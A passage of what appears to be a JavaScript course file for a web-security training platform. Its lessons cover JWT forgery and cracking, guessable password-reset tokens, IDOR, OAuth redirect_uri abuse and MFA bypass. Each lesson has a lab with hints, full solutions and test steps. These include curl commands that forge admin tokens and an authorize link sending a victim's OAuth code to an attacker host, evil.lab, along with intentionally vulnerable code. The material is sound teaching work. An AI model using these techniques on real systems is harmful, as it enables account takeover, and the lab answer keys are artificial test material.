#   Set-Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9.<sig>

# 2. read the payload (base64 is not encryption)
echo eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9 | base64 -d
#   {"user":"guest","role":"user"}

# 3. forge an unsigned admin token (alg:none, empty signature)
H=$(echo -n '{"alg":"none","typ":"JWT"}' | base64)
P=$(echo -n '{"user":"guest","role":"admin"}' | base64)
curl http://id.acme.lab/dashboard -b "session=$H.$P."
#   Admin dashboard: FLAG{alg_none_means_no_signature}
\`\`\`

The server read \`alg\` from the token and, seeing \`none\`, skipped verification entirely. **Fix:** pin the algorithm in the verifier (\`algorithms: ['HS256']\`) and never accept \`none\`.`,
        scenario: {
          motd: 'attacker workstation: curl and base64 are your friends. Type "help" for commands.\n',
          machine: {
            host: 'workstation', user: 'you', ip: '10.10.5.9',
            users: { you: {} },
            fs: { '/home/you/notes.txt': 'target: http://id.acme.lab  (issues JWT session cookies)\n' },
          },
          hosts: {
            '10.10.5.20': { names: ['id.acme.lab'], ports: { 80: { service: 'http', version: 'node 20', http: idServiceHandler } } },
          },
        },
        test: {
          shell: [
            `H=$(echo -n '{"alg":"none","typ":"JWT"}' | base64)`,
            `P=$(echo -n '{"user":"guest","role":"admin"}' | base64)`,
            `curl http://id.acme.lab/dashboard -b "session=$H.$P."`,
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 2 */
    {
      id: 'broken-auth',
      title: 'Broken authentication and password resets',
      summary: 'Credential stuffing, weak lockouts, and reset tokens anyone can guess.',
      minutes: 25,
      body: `
## "Authentication failures" is broader than a login form

[[owasp-top-10|OWASP's]] A07 covers every way an attacker becomes a user they shouldn't be. The login box is only part of it; the **account-recovery** flow is often the weaker door, because it's built once and rarely attacked in testing.

## Attacks on the front door

- **[[credential-stuffing|Credential stuffing]].** Billions of \`email:password\` pairs leaked from other sites are for sale. People reuse passwords, so attackers replay them against your login at scale. Your database was never breached; theirs was.
- **[[password-spraying|Password spraying]].** One common password (\`Winter2024!\`) tried against *many* accounts, slowly, to stay under [[lockout|lockout]] thresholds.
- **[[user-enumeration|Username enumeration]].** If "unknown email" and "wrong password" look different (different text, status code, or **response time**), an attacker can first harvest valid accounts, then target them.

Defenses: [[rate-limiting|rate-limit]] and add [[backoff|exponential backoff]] per account *and* per IP, check passwords against the [[hibp|Have I Been Pwned]] breach list, offer (and for admins, require) [[mfa|MFA]], and keep every "did it work?" signal identical, timing included.

## The weak door: password reset

A reset flow emails a one-time link, \`/reset?token=…\`. Whoever holds a valid token can set a new password, so the token has to be **unguessable and short-lived**. The classic failures:

| Mistake | Why it's exploitable |
|---|---|
| Sequential or counter-based token | Request one for yourself, see \`…token=4816\`, guess \`4817\` is the next victim's |
| Token = \`md5(email)\` or \`base64(email+date)\` | Derived from public data; compute it yourself |
| Token from \`Math.random()\` / \`rand()\` | Not [[csprng\\|cryptographically random]]; often predictable from a few samples (lesson 7) |
| Token never expires / is reusable | A leaked link (proxy logs, [[referer\\|Referer header]]) works forever |
| Reset doesn't invalidate old [[session\\|sessions]] | You reset it, but the attacker's existing session stays alive |

A token must come from a CSPRNG (\`crypto.randomBytes(32)\`, \`secrets.token_urlsafe(32)\`), be stored **[[hash|hashed]]**, expire in minutes, be single-use, and be tied to the one account.

\`\`\`js
// VULNERABLE: a shared counter
let seq = 4000
app.post('/forgot', (req, res) => {
  const token = String(++seq)                 // 4001, 4002, 4003 ...
  resets.set(token, req.body.email)
  mail(req.body.email, \`/reset?token=\${token}\`)
  res.send('If that account exists, we sent a link.')
})
\`\`\`

\`\`\`js
// FIXED: unguessable, hashed, expiring, single-use
app.post('/forgot', async (req, res) => {
  const user = await findUser(req.body.email)
  if (user) {
    const token = crypto.randomBytes(32).toString('base64url')
    await resets.create({ userId: user.id, tokenHash: sha256(token), expiresAt: Date.now() + 15*60_000 })
    mail(user.email, \`/reset?token=\${token}\`)
  }
  res.send('If that account exists, we sent a link.')   // same answer either way
})
\`\`\`

## The reset itself

On reset: look up by **hashed** token, check it hasn't expired or been used, set the new password (hashed with [[password-hashing|argon2]]/bcrypt), mark the token used, and **invalidate all existing sessions** for that user. Re-authentication for sensitive changes (lesson 1 of module 3's [[csrf|CSRF]] fix) belongs here too.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: reset the admin\'s password',
        brief: `**Lumina CMS** emails a password-reset link when you ask. You have your own account (\`demo@lumina.lab\` / \`demo1234\`) and can read your own reset email. The admin account is \`admin@lumina.lab\`. Take it over and read the flag from the admin control panel.

Look closely at the reset token you receive. What does it tell you about the token the *next* person to request a reset will get?`,
        flag: 'FLAG{reset_tokens_must_be_unguessable}',
        hints: [
          'Go to **Forgot password** and request a reset for your own account, `demo@lumina.lab`. The page shows the link that "landed in your inbox". Note the token value.',
          'Request a reset for `admin@lumina.lab` right after. You won\'t see the admin\'s email, but the tokens are handed out from one shared counter, so the admin\'s token is simply the next number after yours.',
          'Visit `/reset?token=<your token + 1>`, set a new password, then sign in as `admin@lumina.lab` with it.',
        ],
        solution: `
1. **Forgot password → \`demo@lumina.lab\`.** The page shows your reset link, e.g. \`/reset?token=4816\`.
2. **Forgot password → \`admin@lumina.lab\`.** You get the generic "if that account exists…" message, but a reset token *was* issued, and tokens come from a single global counter, so it's **4817**.
3. Open \`/reset?token=4817\`, set the password to anything, submit.
4. **Sign in** as \`admin@lumina.lab\` with your new password → the admin control panel shows \`FLAG{reset_tokens_must_be_unguessable}\`.

The token was a predictable counter. **Fix:** generate it from a CSPRNG, store it hashed, expire it in minutes, and make it single-use.`,
        scenario: {
          startUrl: 'http://portal.lumina.lab/',
          hosts: {
            '10.10.5.20': { names: ['portal.lumina.lab'], ports: { 80: { service: 'http', version: 'nginx 1.24', http: luminaHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://portal.lumina.lab/forgot', headers: FORM, body: 'email=demo@lumina.lab' },
            { method: 'POST', url: 'http://portal.lumina.lab/forgot', headers: FORM, body: 'email=admin@lumina.lab' },
            { method: 'POST', url: 'http://portal.lumina.lab/reset', headers: FORM, body: 'token=4817&password=pwned123' },
            { method: 'POST', url: 'http://portal.lumina.lab/login', headers: FORM, body: 'email=admin@lumina.lab&password=pwned123' },
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 3 */
    {
      id: 'jwt-attacks',
      title: 'JWT attacks: weak secrets and key confusion',
      summary: 'When the server verifies properly but the HMAC secret is a dictionary word.',
      minutes: 30,
      body: `
## The signature is only as strong as the secret

Lesson 1 beat a server that didn't really verify. This one *does* verify, correctly, with \`algorithms: ['HS256']\`. The weakness is the **secret**.

[[hs256|HS256]] signs with [[hmac|HMAC]]-SHA256 over a shared secret. Its entire security rests on that secret being long and random. But developers set it to \`secret\`, \`changeme\`, the app's name, or a value copy-pasted from a tutorial. And here's the problem unique to [[stateless|stateless]] tokens: **a valid token hands the attacker everything needed to test secret guesses [[offline-cracking|offline]].** They have \`header.payload\` and the signature, so for each candidate word they compute \`HMAC(word, header.payload)\` and compare. No network, no rate limit: millions of guesses a second on a laptop, billions on a GPU.

\`\`\`
have:  base64url(header) . base64url(payload) . signature
guess: for w in wordlist:  HMAC_SHA256(w, "header.payload")  == signature ?
\`\`\`

Real tools: **[[hashcat|\`hashcat -m 16500\`]]** or **[[john|john]]** with [[rockyou|\`rockyou.txt\`]], and **\`jwt_tool\`** for the whole workflow. Once the secret falls, the attacker **re-signs** any [[payload|payload]] they like (\`role: admin\`, a different \`sub\`, a far-off \`exp\`) and it verifies cleanly, because now they hold the real key.

## Other JWT attacks worth knowing

- **[[alg-none|\`alg:none\`]]**: lesson 1. Verifier trusts the header.
- **[[key-confusion|Key confusion]] ([[rs256|RS256]] → HS256).** If a server verifies RS256 ([[asymmetric|asymmetric]]) but can be tricked into HS256, an attacker signs with HMAC using the server's *public* key as the secret. The public key isn't secret, so the forgery verifies. Cause: using one "verify" call that picks the algorithm from the token.
- **[[jwt-kid|\`kid\`]] injection.** The \`kid\` (key id) header picks which key to use. If it's used to read a file or run a query unsanitised, it becomes [[path-traversal|path traversal]] or [[sqli|SQL injection]], and can even point the verifier at an attacker-known key.
- **[[jku|\`jku\`]]/\`x5u\` abuse.** Headers that tell the server to fetch the verification key from a URL. Point it at attacker-controlled hosting and the server fetches *your* key.

## The fixes

- **A long, random secret**: 32+ bytes from a [[csprng|CSPRNG]], stored as an [[environment-variable|env var]] or in a [[secret-manager|secret manager]], never in the repo. This alone kills the cracking attack.
- **Pin algorithms**, as in lesson 1, and keep signing and verifying keys separate for asymmetric algs.
- **[[allowlist|Allowlist]] \`kid\`, \`jku\`, \`x5u\`** or ignore them; never fetch keys from a URL in the token.
- Prefer a vetted library and keep it current. Many of these were library bugs before they were config bugs.
`,
      challenge: {
        type: 'terminal',
        title: 'Lab: crack the token, mint an admin',
        brief: `The API at **http://api.acme.lab** issues HS256 tokens and guards \`/admin\` behind \`role: admin\`. You have a low-privilege account (\`alice\` / \`alice123\`). The workstation has a \`jwt\` tool (\`decode\`, \`crack\`, \`sign\`) and a wordlist at \`/opt/wordlists/common.txt\`.

Log in, get your token, crack the signing secret offline, and sign yourself an admin token.`,
        flag: 'FLAG{weak_secrets_crack_in_seconds}',
        hints: [
          'Get a token and save it: `curl -s http://api.acme.lab/login -d "user=alice&pass=alice123" -o /tmp/tok`. Inspect it with `jwt decode "$(cat /tmp/tok)"`.',
          'Crack the HMAC secret against the wordlist: `jwt crack "$(cat /tmp/tok)" /opt/wordlists/common.txt`. It prints the secret when a word\'s signature matches.',
          'Sign a new token with the cracked secret and call /admin: `jwt sign <secret> \'{"user":"alice","role":"admin"}\'` then `curl http://api.acme.lab/admin -H "Authorization: Bearer <token>"`.',
        ],
        solution: `
\`\`\`
# 1. get a normal-user token
curl -s http://api.acme.lab/login -d "user=alice&pass=alice123" -o /tmp/tok
jwt decode "$(cat /tmp/tok)"
#   header:  {"alg":"HS256","typ":"JWT"}
#   payload: {"user":"alice","role":"user"}

# 2. crack the HMAC secret offline against the wordlist
jwt crack "$(cat /tmp/tok)" /opt/wordlists/common.txt
#   gandalf

# 3. re-sign a forged payload with the cracked secret
jwt sign gandalf '{"user":"alice","role":"admin"}' > /tmp/admin

# 4. use it
curl http://api.acme.lab/admin -H "Authorization: Bearer $(cat /tmp/admin)"
#   admin access granted to alice: FLAG{weak_secrets_crack_in_seconds}
\`\`\`

The server verified the signature correctly, but the secret was a dictionary word (\`gandalf\`), so the HMAC fell to a wordlist in milliseconds. **Fix:** a 32-byte random secret from a secret manager.`,
        scenario: {
          motd: 'attacker workstation. Tools: curl, base64, jwt (decode|crack|sign). Type "help".\n',
          machine: {
            host: 'workstation', user: 'you', ip: '10.10.5.9',
            users: { you: {} },
            bins: { '/usr/local/bin/jwt': jwtTool },
            fs: {
              '/usr/local/bin/jwt': { c: '\x7fELF', m: '755' },
              '/opt/wordlists/common.txt': WORDLIST,
              '/home/you/notes.txt': 'api.acme.lab issues HS256 tokens. my creds: alice / alice123\n',
            },
          },
          hosts: {
            '10.10.5.30': { names: ['api.acme.lab'], ports: { 80: { service: 'http', version: 'node 20', http: apiHandler } } },
          },
        },
        test: {
          shell: [
            'curl -s http://api.acme.lab/login -d "user=alice&pass=alice123" -o /tmp/tok',
            'jwt crack "$(cat /tmp/tok)" /opt/wordlists/common.txt > /tmp/secret',
            `jwt sign "$(cat /tmp/secret)" '{"user":"alice","role":"admin"}' > /tmp/admin`,
            'curl http://api.acme.lab/admin -H "Authorization: Bearer $(cat /tmp/admin)"',
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 4 */
    {
      id: 'idor',
      title: 'IDOR and broken object-level authorization',
      summary: 'The most common API bug: the server checks you\'re logged in, but not that the thing is yours.',
      minutes: 25,
      body: `
## Authentication is not authorization

A logged-in request proves *who* you are. It says nothing about *what* you may touch. **[[bola|Broken Object-Level Authorization]] (BOLA)** (the field name [[idor|IDOR]], Insecure Direct Object Reference, is the same bug) is when an endpoint takes an object id from the request and returns or changes that object **without checking you own it**. It is [[owasp-top-10|OWASP API Security]]'s #1, and it's everywhere because the missing check is invisible: the happy path works perfectly.

\`\`\`js
// VULNERABLE: authenticated, but not authorized
app.get('/api/invoices/:id', requireLogin, async (req, res) => {
  const invoice = await db.invoices.find(req.params.id)   // whose invoice? nobody asked
  res.json(invoice)
})
\`\`\`

\`GET /api/invoices/1050\` returns your invoice. \`GET /api/invoices/1001\` returns someone else's. The server only confirmed you were *a* user, not the *right* user.

## Finding it

- **Change the id.** Sequential integers (\`/users/1042\`) are the obvious case: decrement and walk. [[uuid|UUIDs]] are *not* a fix: if the object leaks its id anywhere (a list endpoint, an email, a shared link), an attacker still has it; [[authorization|authorization]] is still required.
- **Look in every channel.** The id can be in the path, a query param, a JSON field, a hidden form input, a [[cookie|cookie]], or a batch request. Tools like [[burp|Burp]]'s **Autorize** replay your requests as another user and flag any that still succeed.
- **Write, not just read.** \`POST /api/invoices/1001/refund\`, \`PATCH /api/users/1001 {role:"admin"}\`, \`DELETE /api/files/55\`. Object-level checks are needed on every verb.
- **Function-level too ([[bfla|BFLA]]).** A plain user calling \`/api/admin/users\` that forgot to check role is the same class of bug one level up.

## The fix: check ownership on every object access

\`\`\`js
// FIXED: scope the query to the caller, or check and 404
app.get('/api/invoices/:id', requireLogin, async (req, res) => {
  const invoice = await db.invoices.findOne({ id: req.params.id, ownerId: req.user.id })
  if (!invoice) return res.sendStatus(404)   // 404, not 403: don't confirm it exists
  res.json(invoice)
})
\`\`\`

Principles that make this systematic:

- **Scope queries to the [[principal|principal]].** \`WHERE owner_id = :me\` makes forgetting the check return nothing instead of someone's data. Best when the data model allows it.
- **Centralize authorization.** A policy layer (\`can(user, 'read', invoice)\`) called on every access beats a hand-written \`if\` in each handler that someone will forget.
- **[[deny-by-default|Deny by default]]**, and return **404** for objects the user may not see, so you don't even confirm they exist.
- **Don't rely on unguessable ids** as the control. They reduce discovery; they are not authorization.
- **Test it:** for every object endpoint, add a test that user A cannot touch user B's object.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: read an invoice that isn\'t yours',
        brief: `**Billbox** shows each customer their invoices. Sign in as \`alice\` / \`alice123\` and open one of your invoices. There's a confidential internal invoice on this system, \`INV-1001\`, that you were never meant to see. Read it.`,
        flag: 'FLAG{the_server_forgot_to_check_ownership}',
        hints: [
          'Sign in, open one of your own invoices, and look at the URL, e.g. `/invoices/INV-1050`. The id is right there and it\'s sequential.',
          'The server checks you\'re logged in but not that the invoice belongs to you. Change the id in the address bar (or use the Request builder).',
          'Open `/invoices/INV-1001`.',
        ],
        solution: `
1. Sign in as \`alice\` / \`alice123\`. Your invoices are \`INV-1050\`, \`INV-1051\`.
2. Open one. The URL is \`/invoices/INV-1050\`. Nothing in it ties to *you* except your session cookie.
3. Change the id: \`/invoices/INV-1001\`. The server happily returns it, because it only checked that you were logged in. The notes field holds \`FLAG{the_server_forgot_to_check_ownership}\`.

**Fix:** scope the lookup to the caller (\`findOne({ id, ownerId: req.user.id })\`) and return 404 otherwise.`,
        scenario: {
          startUrl: 'http://app.billbox.lab/',
          hosts: {
            '10.10.5.40': { names: ['app.billbox.lab'], ports: { 80: { service: 'http', version: 'gunicorn 22.0', http: billboxHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://app.billbox.lab/login', headers: FORM, body: 'username=alice&password=alice123' },
            { url: 'http://app.billbox.lab/invoices/INV-1001' },
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 5 */
    {
      id: 'oauth',
      title: 'OAuth and SSO pitfalls',
      summary: 'redirect_uri, state and the authorization code: where "sign in with" flows leak.',
      minutes: 30,
      body: `
## A 90-second model of OAuth 2.0 / OIDC

"[[oauth|Sign in with Google/GitHub/Okta]]" is the **[[auth-code-flow|authorization-code flow]]**. Three parties: the **user**, the **client** (the app they're using), and the **[[idp|authorization server]] / IdP** (who they log in with).

\`\`\`
1. App sends user to:  GET https://idp/authorize?client_id=APP&redirect_uri=https://app/callback
                               &response_type=code&scope=openid&state=RANDOM
2. User authenticates at the IdP and approves.
3. IdP redirects back:  302 https://app/callback?code=ONE_TIME_CODE&state=RANDOM
4. App's server swaps the code (plus its client_secret) at the IdP's /token endpoint
   for an access/ID token. The code is single-use and short-lived.
\`\`\`

The **code** is a [[bearer-token|bearer secret]] for those few seconds. Whoever holds it can complete step 4. Two request parameters do the security work, and both are classic bug sources.

## redirect_uri: must be an exact allowlist

[[redirect-uri|\`redirect_uri\`]] tells the IdP where to send the code. If the IdP doesn't check it **strictly against the values the client registered**, an attacker makes a link to the *real* IdP with \`redirect_uri\` pointed at a server they control. A victim who is already logged in clicks it, the IdP mints a code and sends it **to the attacker**. [[account-takeover|Account takeover]].

The validation has to be an **exact, full-string match** against registered URIs. The ways it's gotten wrong:

| Weak check | Bypass |
|---|---|
| \`startsWith("https://app.example.com")\` | \`https://app.example.com.evil.com\`, \`https://app.example.com@evil.com\` |
| Allow any path on the host | An **[[open-redirect\\|open redirect]]** on the app (\`/go?to=…\`) bounces the code onward to the attacker |
| Allow [[subdomain\\|subdomains]] | A [[subdomain-takeover\\|takeover of any subdomain]], or a user-content subdomain, catches codes |
| Ignore the query/fragment | Appended params change where the code lands |

An open redirect anywhere on an [[allowlist|allowlisted]] host is enough. The code lands on the trusted host, then the redirect forwards it (often with the query, or in the fragment via the [[referer|Referer]]) to the attacker.

## state: your CSRF defence

[[oauth-state|\`state\`]] is a random value the client generates, sends in step 1, and must verify in step 3. It ties the callback to the browser that started the flow. Omit it and an attacker can perform a **[[login-csrf|login CSRF]]**: run the first half with *their* account and trick you into completing it, so you end up logged in as them (and type your card number into their account). Use \`state\` (or [[oidc|OIDC]] \`nonce\`) and reject any callback whose value doesn't match.

## Other sharp edges

- **Leaking the code via Referer or logs.** Anything on the callback page (analytics, third-party scripts) can see the URL with the code. Swap the code for a token immediately, server-side.
- **[[implicit-flow|Implicit flow]]** (\`response_type=token\`) put the [[access-token|access token]] straight in the URL fragment. It's deprecated; use code flow with **[[pkce|PKCE]]**, which binds the code to the client that started the flow so a stolen code can't be redeemed.
- **Scope creep and mix-up.** Request [[least-privilege|least privilege]]; verify the token's \`iss\`/\`aud\` so a token from one IdP or client can't be replayed at another.

## The fix, in one line each

Exact-match \`redirect_uri\` against a registered allowlist; always use and verify \`state\`; use PKCE; exchange the code server-side at once; and keep *no* open redirects on any allowlisted host.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: steal a colleague\'s authorization code',
        brief: `**Acme** uses its own SSO at \`sso.acme.lab\`. The app is at \`app.acme.lab\`; you also control \`evil.lab\`. The SSO's \`/authorize\` does not check \`redirect_uri\` against what the app registered.

A support engineer, **Dana**, stays signed in to Acme SSO and will open any link you report on the app's **Helpdesk**. Craft an authorize link that sends *her* authorization code to your server at \`http://evil.lab/grab\`, and report it. You can sign in to the SSO yourself (any password) to explore the normal flow first.`,
        flag: 'FLAG{redirect_uri_must_be_an_allowlist}',
        hints: [
          'From the app home, click **Sign in with Acme SSO** and watch the Network tab: the flow is `sso.acme.lab/authorize?...&redirect_uri=http://app.acme.lab/callback` → a 302 back to the callback with `?code=...`.',
          'Change `redirect_uri` to your server. Build: `http://sso.acme.lab/authorize?client_id=acme-webapp&response_type=code&redirect_uri=http://evil.lab/grab&state=x`. If you open it yourself you get *your* code at evil.lab, but you need Dana\'s.',
          'Paste that same authorize link into the **Helpdesk** form. Dana opens it while signed in to SSO, so the IdP issues *her* code and redirects it to evil.lab/grab.',
        ],
        solution: `
1. On the app, click **Sign in with Acme SSO** and read the Network tab. The authorize request carries \`redirect_uri=http://app.acme.lab/callback\`; the IdP 302s back to \`/callback?code=…\`.
2. The IdP never checks \`redirect_uri\`, so craft one pointing at your server:

\`\`\`
http://sso.acme.lab/authorize?client_id=acme-webapp&response_type=code&redirect_uri=http://evil.lab/grab&state=x
\`\`\`

3. Go to **Helpdesk** and report that link. Dana, signed in to Acme SSO, opens it; the IdP issues an authorization code **for Dana** and redirects her browser to \`http://evil.lab/grab?code=…\`. Your server logs it and reveals \`FLAG{redirect_uri_must_be_an_allowlist}\`. You could now exchange that code at \`/token\` for Dana's access token.

**Fix:** the IdP must match \`redirect_uri\` exactly against the client's registered URIs, and the app must carry no open redirects.`,
        scenario: {
          startUrl: 'http://app.acme.lab/',
          hosts: {
            '10.10.9.10': { names: [SSO_HOST], ports: { 80: { service: 'http', version: 'keycloak', http: ssoHandler } } },
            '10.10.9.20': { names: ['app.acme.lab'], ports: { 80: { service: 'http', version: 'nginx 1.24', http: appHandler } } },
            '10.10.9.66': { names: [EVIL_HOST], ports: { 80: { service: 'http', version: 'python http.server', http: evilHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://app.acme.lab/helpdesk', headers: FORM, body: `url=${enc('http://sso.acme.lab/authorize?client_id=acme-webapp&response_type=code&redirect_uri=http://evil.lab/grab&state=x')}` },
          ],
        },
      },
    },

    /* ------------------------------------------------------------------ 6 */
    {
      id: 'mfa-bypass',
      title: 'MFA and rate-limit bypasses',
      summary: 'A second factor only helps if the server actually requires it.',
      minutes: 25,
      body: `
## A 2FA page is not 2FA

[[mfa|Multi-factor authentication]] is supposed to mean: *even with your password, I can't get in without your second factor.* That guarantee lives entirely in the **server's enforcement**. A page that asks for a code is just a page. If the request that matters doesn't *check* that the second factor passed, the whole control is theatre.

The most common implementation bug is exactly this. Login is built as two steps:

\`\`\`js
// step 1, VULNERABLE: the session is already fully authenticated
app.post('/login', async (req, res) => {
  const user = await verifyPassword(req.body)
  if (!user) return res.sendStatus(401)
  req.session.userId = user.id          // <-- you are now logged in
  res.redirect('/verify-2fa')           // the 2FA page is just the next screen
})

app.get('/dashboard', requireLogin, (req, res) => {   // requireLogin only checks userId
  res.render('dashboard')                              // never checks that 2FA passed
})
\`\`\`

The attacker, who has the password but not the phone, logs in at step 1 and then simply **navigates straight to \`/dashboard\`**, skipping \`/verify-2fa\`. The [[session|session]] already says "logged in".

## The family of MFA bypasses

| Bug | What the attacker does |
|---|---|
| **Not enforced** (above) | Request a post-login page directly; never submit a code |
| **Verify trusts the client** | Response has \`{"mfa":false}\`; change it to \`true\`, or flip the step-1 redirect's \`?verified=1\` |
| **No [[rate-limiting\\|rate limit]] on the code** | Brute-force a 6-digit [[totp\\|TOTP]] (1,000,000 options): minutes if unthrottled |
| **Code reuse / no expiry** | Replay a code seen once; or the same code works for a long window |
| **Backup codes weak** | Sequential or short backup codes, no [[lockout\\|lockout]] |
| **Flawed "remember this device"** | A forgeable or guessable trusted-device [[cookie\\|cookie]] skips 2FA forever |
| **Reset/recovery skips MFA** | The password-reset flow logs you in without the second factor |

## Rate limiting is a security control, not just ops

The 6-digit code is only strong because you get a few tries. Lockout and [[backoff|backoff]] must apply to the **2FA endpoint**, the **login endpoint**, and **password reset**, per account and per IP. Watch for the subtle gaps: throttling by IP only (rotate IPs), throttling login but not the code check, or a counter that resets when a new code is sent (request a new code every N tries).

## The fixes

- **Enforce the factor on the thing that matters.** Keep the session in a \`pending_mfa\` state after step 1; grant no access until the code verifies. Have \`requireLogin\` (or a gate on every sensitive route) assert \`session.mfaPassed === true\`. Better: make step 1 issue only a short-lived token that \`/verify\` exchanges for the real session.
- **Verify server-side**, never from a client field.
- **Rate-limit and lock out** the code check; expire codes in ~30-60s and make them single-use.
- **Protect every door**: reset, recovery, "remember me", and API tokens must not be a way around MFA.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: walk past the 2FA prompt',
        brief: `A password dump gave you working credentials for the **Sentinel** admin console: \`j.okafor@sentinel.lab\` / \`autumn2023\`. The console demands a 6-digit authenticator code after the password, and you don't have Jola's phone.

Sign in with the password and reach the dashboard anyway. The flag is on it.`,
        flag: 'FLAG{a_2fa_page_is_not_2fa}',
        hints: [
          'Sign in with the password. You land on the 2FA page and notice your session cookie is already set. Submitting a wrong code just fails; you don\'t need to submit one at all.',
          'The 2FA page is just a page. Where would it have sent you *after* a correct code? Try going there directly.',
          'Navigate straight to `/dashboard` (address bar or Request builder) instead of entering a code.',
        ],
        solution: `
1. Sign in as \`j.okafor@sentinel.lab\` / \`autumn2023\`. You're shown the "enter your 6-digit code" page, but the session cookie is already set, and entering a wrong code just errors.
2. The server authenticated you at step 1 and only *displays* the 2FA page; the dashboard checks that a session exists, not that 2FA passed. Go straight to \`/dashboard\`.
3. The console loads, note says "Second factor NOT verified, yet here you are", and the flag is \`FLAG{a_2fa_page_is_not_2fa}\`.

**Fix:** keep the session \`pending_mfa\` until the code verifies, and gate \`/dashboard\` (and every sensitive route) on \`mfaPassed === true\`.`,
        scenario: {
          startUrl: 'http://vault.sentinel.lab/',
          hosts: {
            '10.10.5.60': { names: ['vault.sentinel.lab'], ports: { 80: { service: 'http', version: 'express', http: sentinelHandler } } },
          },
        },
        test: {
          http: [
            { method: 'POST', url: 'http://vault.sentinel.lab/login', headers: FORM, body: 'email=j.okafor@sentinel.lab&password=autumn2023' },
            { url: 'http://vault.sentinel.lab/dashboard' },
          ],
        },
      },
    },
  ],
}
